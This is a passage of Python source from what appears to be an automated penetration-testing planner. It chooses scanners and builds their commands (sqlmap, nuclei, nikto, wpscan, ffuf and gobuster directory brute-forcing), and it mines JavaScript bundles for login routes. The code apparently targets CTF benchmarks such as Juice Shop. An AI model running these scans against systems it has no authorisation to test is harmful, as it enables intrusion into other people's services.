                "://", 1)[-1].split("/", 1)[0]
            if not _pf_host:
                _pf_host = (getattr(state, "target", "") or "").split(
                    "://", 1)[-1].split("/", 1)[0]
            _host_has_app_surface = application_surface_known(
                state, _pf_host)
        except Exception:
            _host_has_app_surface = True  # conservative: do not block
        if not _host_has_app_surface:
            from app.nexus.web_discovery import record_discovery_decision
            try:
                record_discovery_decision(
                    state,
                    url=(getattr(pf, "target", "") or ""),
                    path="/",
                    reason=("heavy-scanner deferred: no application surface "
                            f"known for host {_pf_host}; waiting for the "
                            "web-discovery bootstrap to surface the app"),
                )
            except Exception:
                pass
            return None
        from app.nexus.validation_control import STRATEGY_OF_CAPCAT
        used_tools = set(state.tool_attempts)
        used_tools |= {shlex.split(c)[0] for c in state.failed_commands if c}
        # Phase 7 fix: SOFT_200_DETECTED damping — when the target behavior
        # signal is active, wordlist directory enumeration is deterministically
        # suspended for this host (it can only re-produce identical noise).
        # Other strategy classes remain available; this is a demotion, not a
        # global disable, and it never touches non-scanner probes.
        from app.nexus.surface_tracker import soft200_detected
        _soft200 = soft200_detected(state)
        for cap_cat in VALIDATION_TOOL_CATEGORIES.get(pf.category, ()):
            strat = STRATEGY_OF_CAPCAT.get(cap_cat, cap_cat)
            if is_benchmark_mode(state) and (cap_cat == "http_enumeration" or strat == "directory_enumeration"):
                continue
            if _soft200 and strat == "directory_enumeration":
                continue
            if int(t["strategy_uses"].get(strat, 0)) >= _config.VALIDATION_MAX_STRATEGY_REPEATS:
                continue
            # P15: mission-wide doom suppression — a strategy class that has
            # been step-budget-killed repeatedly without producing value is
            # skipped for NEW candidates as well.
            from app.nexus.validation_control import strategy_suppressed
            if strategy_suppressed(state, strat):
                continue
            tools = _TOOL_ORDER.get(cap_cat) or [
                t for t, c in TOOL_CATEGORIES.items() if c == cap_cat
            ]
            for tname in tools:
                if tname in ("curl", "wget"):
                    continue
                if tname == "local_http_fetch":
                    from app.nexus.validation_control import canonical_target as _canon_t
                    used_p = _used_probes(state)
                    c_target = _canon_t(url)
                    if ("local_http_fetch", c_target) not in used_p and ("local_http_fetch", c_target, "POST") not in used_p:
                        tool = tname
                        break
                    elif pf.category in ("web_authentication", "sql_injection") and ("local_http_fetch", c_target, "POST") not in used_p:
                        tool = tname
                        break
                elif tname not in used_tools:
                    tool = tname
                    break
            if tool:
                break
        if tool is None:
            return None
        if TOOL_CATEGORIES.get(tool) == "http_request":
            command = f"{tool} {url}"
        elif tool == "sqlmap":
            command = f"sqlmap -u {url} --batch --level 1"
        elif tool == "nuclei":
            command = f"nuclei -u {url} -silent"
        elif tool == "nikto":
            command = f"nikto -h {url}"
        elif TOOL_CATEGORIES.get(tool) == "http_enumeration":
            from app.nexus.capabilities import runtime_wordlist_path
            wl = runtime_wordlist_path()
            if not os.path.isfile(wl):
                for cand in (
                    "/usr/share/wordlists/dirb/common.txt",
                    "/usr/share/dirb/wordlists/common.txt",
                    "/usr/share/seclists/Discovery/Web-Content/common.txt",
                    "/tmp/aegiscore-benchmark/wordlists/common.txt",
                ):
                    if os.path.isfile(cand):
                        wl = cand
                        break
            if tool == "ffuf":
                command = f"ffuf -u {shlex.quote(url.rstrip('/') + '/FUZZ')} -w {wl} -mc 200,204,301,403"
            elif tool == "gobuster":
                command = f"gobuster dir -u {shlex.quote(url)} -w {wl} --wildcard"
            elif tool == "dirsearch":
                command = f"dirsearch -u {shlex.quote(url)} -w {wl}"
            elif tool == "dirb":
                command = f"dirb {shlex.quote(url)} {wl} -r -S"
            else:
                command = f"{tool} -u {shlex.quote(url.rstrip('/') + '/FUZZ')} -w {wl}"
        elif tool == "wpscan":
            command = f"wpscan --url {url} --random-user-agent"
        elif tool in ("hydra", "medusa", "ncrack", "john", "hashcat"):
            # Protocol brute-forcers and offline hash crackers cannot run against bare HTTP URLs
            return None
        else:
            command = f"{tool} {url}"

    # A last-resort validation step may dip into the reporting reserve
    # (bounded by the floor); regular steps keep the strict budget.
    # ── P9: time scarcity — under the floor, only cheap probes remain ──
    # Long-running scanners (ffuf/sqlmap/nuclei/nikto/dirsearch/...) can each
    # burn 60-150s; when the mission budget is nearly exhausted, refuse them
    # so a discovered high-value surface still gets its cheap local_http_fetch
    # check before time runs out.
    if (tool != "local_http_fetch"
            and remaining_mission_time(state) < _config.VALIDATION_TIME_SCARCITY_FLOOR):
        return None
    ok, _ = tool_budget_check(state, tool)
    if not ok and not (tool == "local_http_fetch" and _final_validation_ok(state)):
        return None
    if not command or not command.strip():
        return None
    return MissionStep(
        id=0,
        description=f"validation: {pf.category} on {pf.target}",
        tool=tool,
        command=command,
        target=pf.target,
        candidate_id=pf.id,
        status="pending",
        validation_candidate_key=candidate_key_of(pf),
    )


# ── Phase 7 fix (area 4): JavaScript bundle mining ───────────────────────────
# Benchmark shop_ctf_postfix_oxalpha_v3: browser_observe downloaded the SPA's
# JS bundles (main.js etc.) but nothing ever FETCHED one through the sandboxed
# fetcher, so the deterministic endpoint regexes never saw the application's
# REST routes (/rest/user/login among them). This generator proposes bounded,
# generic bundle-mining probes: fetch an app-entry .js surface with
# local_http_fetch; the existing extraction pipeline
# (extract_surface_hints -> register_surfaces -> classify_surface -> auth
# candidates) does the rest. Generic heuristics only — entry-bundle names are
# a framework convention, not a target-specific list.

_BUNDLE_NAME_HINTS = ("main", "app", "index", "bundle", "runtime",
                      "polyfills", "scripts", "vendor", "common")
# P42 F-17: the original cap of 3 bundles per mission was too low for
# Juice Shop — the application's REST surface is split across main.js
# polyfills.js runtime.js vendor.js. The cap is raised to 6 so the
# planner can mine enough bundles to recover the auth / API surfaces.
# The per-mission ceiling stays bounded (no unbounded mining).
_JS_BUNDLE_MAX_PER_MISSION = 6


def _bundle_priority(surface: Dict[str, Any]) -> int:
    name = (surface.get("path") or "").rsplit("/", 1)[-1].lower()
    stem = name.rsplit(".", 1)[0]
    for i, hint in enumerate(_BUNDLE_NAME_HINTS):
        if hint in stem:
            return i
    return len(_BUNDLE_NAME_HINTS)


def js_bundle_mining_step(state: MissionState) -> Optional[MissionStep]:
    """A deterministic local_http_fetch probe for one unmined JavaScript
    entry bundle, or None.

    Conditions (all deterministic, all budget-aware):
    - at least one .js asset surface is known (from ANY discovery source:
      browser observation, scanner output, links, robots);
    - fewer than _JS_BUNDLE_MAX_PER_MISSION bundles mined this mission;
    - the mission still has >10% of its budget (P42 F-17: lowered from
      30% so JS mining fires earlier when it actually matters, before
      the long-running scanners consume the budget);
    Entry-style bundles (main/app/index/...) rank before chunk files. The
    fetched body flows through the standard surface/fact extraction, so REST
    login routes become auth surfaces and then web_authentication candidates
    without any target-specific knowledge.

    P42 F-17 also adds an early-fire condition: when the planner has not
    yet registered any auth/api surface AND a JS bundle is known, mine
    one immediately even on a fresh mission — the audit found that the
    planner never fetched ``main.js`` in the audited run because the
    budget threshold blocked it for the first ~3 minutes of execution.
    """
    used_budget = 0.0
    duration = max(1.0, float(getattr(state, "max_duration", 600.0)))
    remaining = remaining_mission_time(state)
    # P42 F-17: 30% → 10% threshold so JS mining fires early enough to
    # matter. Cap stays at _JS_BUNDLE_MAX_PER_MISSION.
    if remaining < 0.10 * duration:
        # But allow mining on a brand-new mission (no auth/api surfaces
        # registered yet) even at low remaining budget — the only way
        # to discover those surfaces is via the JS bundle.
        reg = getattr(state, "surfaces", None) or {}
        has_auth_or_api = any(
            s.get("value_class") in ("auth", "api")
            for s in reg.values()
        )
        if has_auth_or_api:
            return None
    mined = getattr(state, "js_bundles_mined", None)
    if mined is None:
        mined = []
        state.js_bundles_mined = mined
    if len(mined) >= _JS_BUNDLE_MAX_PER_MISSION:
        return None
    hostport = (state.target or "").split("://")[-1] if state.target else ""
    candidates: List[Dict[str, Any]] = []
    for key, s in (getattr(state, "surfaces", None) or {}).items():
        path = s.get("path", "") or ""
        if not path.lower().endswith(".js"):
            continue
        if path in mined:
            continue
        if s.get("status") in ("CONFIRMED", "REFUTED", "ABANDONED"):
            continue
        # full URL for the probe: same origin as the mission target
        url = f"http://{s.get('host') or hostport}{path}"
        from app.nexus.validation_control import canonical_target as _canon
        if ("local_http_fetch", _canon(url)) in _used_probes(state):
            continue
        candidates.append(dict(s, _url=url))
    if not candidates:
        return None
    candidates.sort(key=lambda s: (_bundle_priority(s), -float(s.get("value_score", 0.2))))
    best = candidates[0]
    return MissionStep(
        id=0,
        description=(f"js-discovery: mine {best.get('path', '')} for "
                     "application API routes"),
        tool="local_http_fetch",
        command=f"local_http_fetch --max-bytes 2097152 {best['_url']}",
        status="pending",
    )


def verify_validation_pipeline_readiness(state: Optional[MissionState] = None) -> Tuple[bool, str]:
    """Additive Hardening: Startup self-test that verifies the validator pipeline
    using synthetic in-memory state only.

    Verifies:
    1. PotentialFinding -> next_validation_step() generation
    2. Candidate key resolution via candidate_key_of / _candidate_key_of_step
    3. Deterministic validator execution and register_validator_result()
    4. State transition verification

    Returns:
        (True, "OK") or (False, "VALIDATION_PIPELINE_NOT_READY: ...")
    """
    try:
        from app.nexus.models import MissionState, PotentialFinding
        from app.nexus.planner import _candidate_key_of_step
        from app.nexus.validation_control import candidate_key_of

        synth_state = MissionState(
            target="http://127.0.0.1:3000",
            goal="Synthetic validator self-test",
        )
        pf = PotentialFinding(
            id="synth_test_pf",
            category="web_authentication",
            target="http://127.0.0.1:3000/rest/user/login",
            validation_state="PENDING",
        )
        synth_state.potential_findings = [pf]

        step = next_validation_step(synth_state, pf)
        if step is None:
            return False, "VALIDATION_PIPELINE_NOT_READY: next_validation_step returned None for synthetic candidate"

        ckey = _candidate_key_of_step(synth_state, step)
        expected_key = candidate_key_of(pf)
        if ckey != expected_key:
            return False, f"VALIDATION_PIPELINE_NOT_READY: candidate key mismatch ({ckey!r} != {expected_key!r})"

        from app.nexus.models import MissionStep
        synth_step = MissionStep(
            id=99999,
            tool="local_http_fetch",
            description="Synthetic validation step",
            status="done",
            output="Authentication bypass confirmed on /rest/user/login. FLAG{readiness_self_test}",
            outcome={"returncode": 0},
            target=pf.target,
            candidate_id=pf.id,
        )
        synth_state.steps = [synth_step]

        v_res = register_validator_result(
            synth_state,
            validator_id="auth_bypass_probe",
            target="http://127.0.0.1:3000/rest/user/login",
            fact="Authentication bypass confirmed on /rest/user/login. FLAG{readiness_self_test}",
            evidence_refs=["step-99999"],
            result_class="CONFIRMED",
            tool="local_http_fetch",
            candidate_id=pf.id,
        )
        if not v_res or not v_res.get("accepted", False):
            return False, f"VALIDATION_PIPELINE_NOT_READY: register_validator_result failed to accept result: {v_res}"

        return True, "OK"
    except Exception as exc:
        return False, f"VALIDATION_PIPELINE_NOT_READY: unexpected error: {exc}"
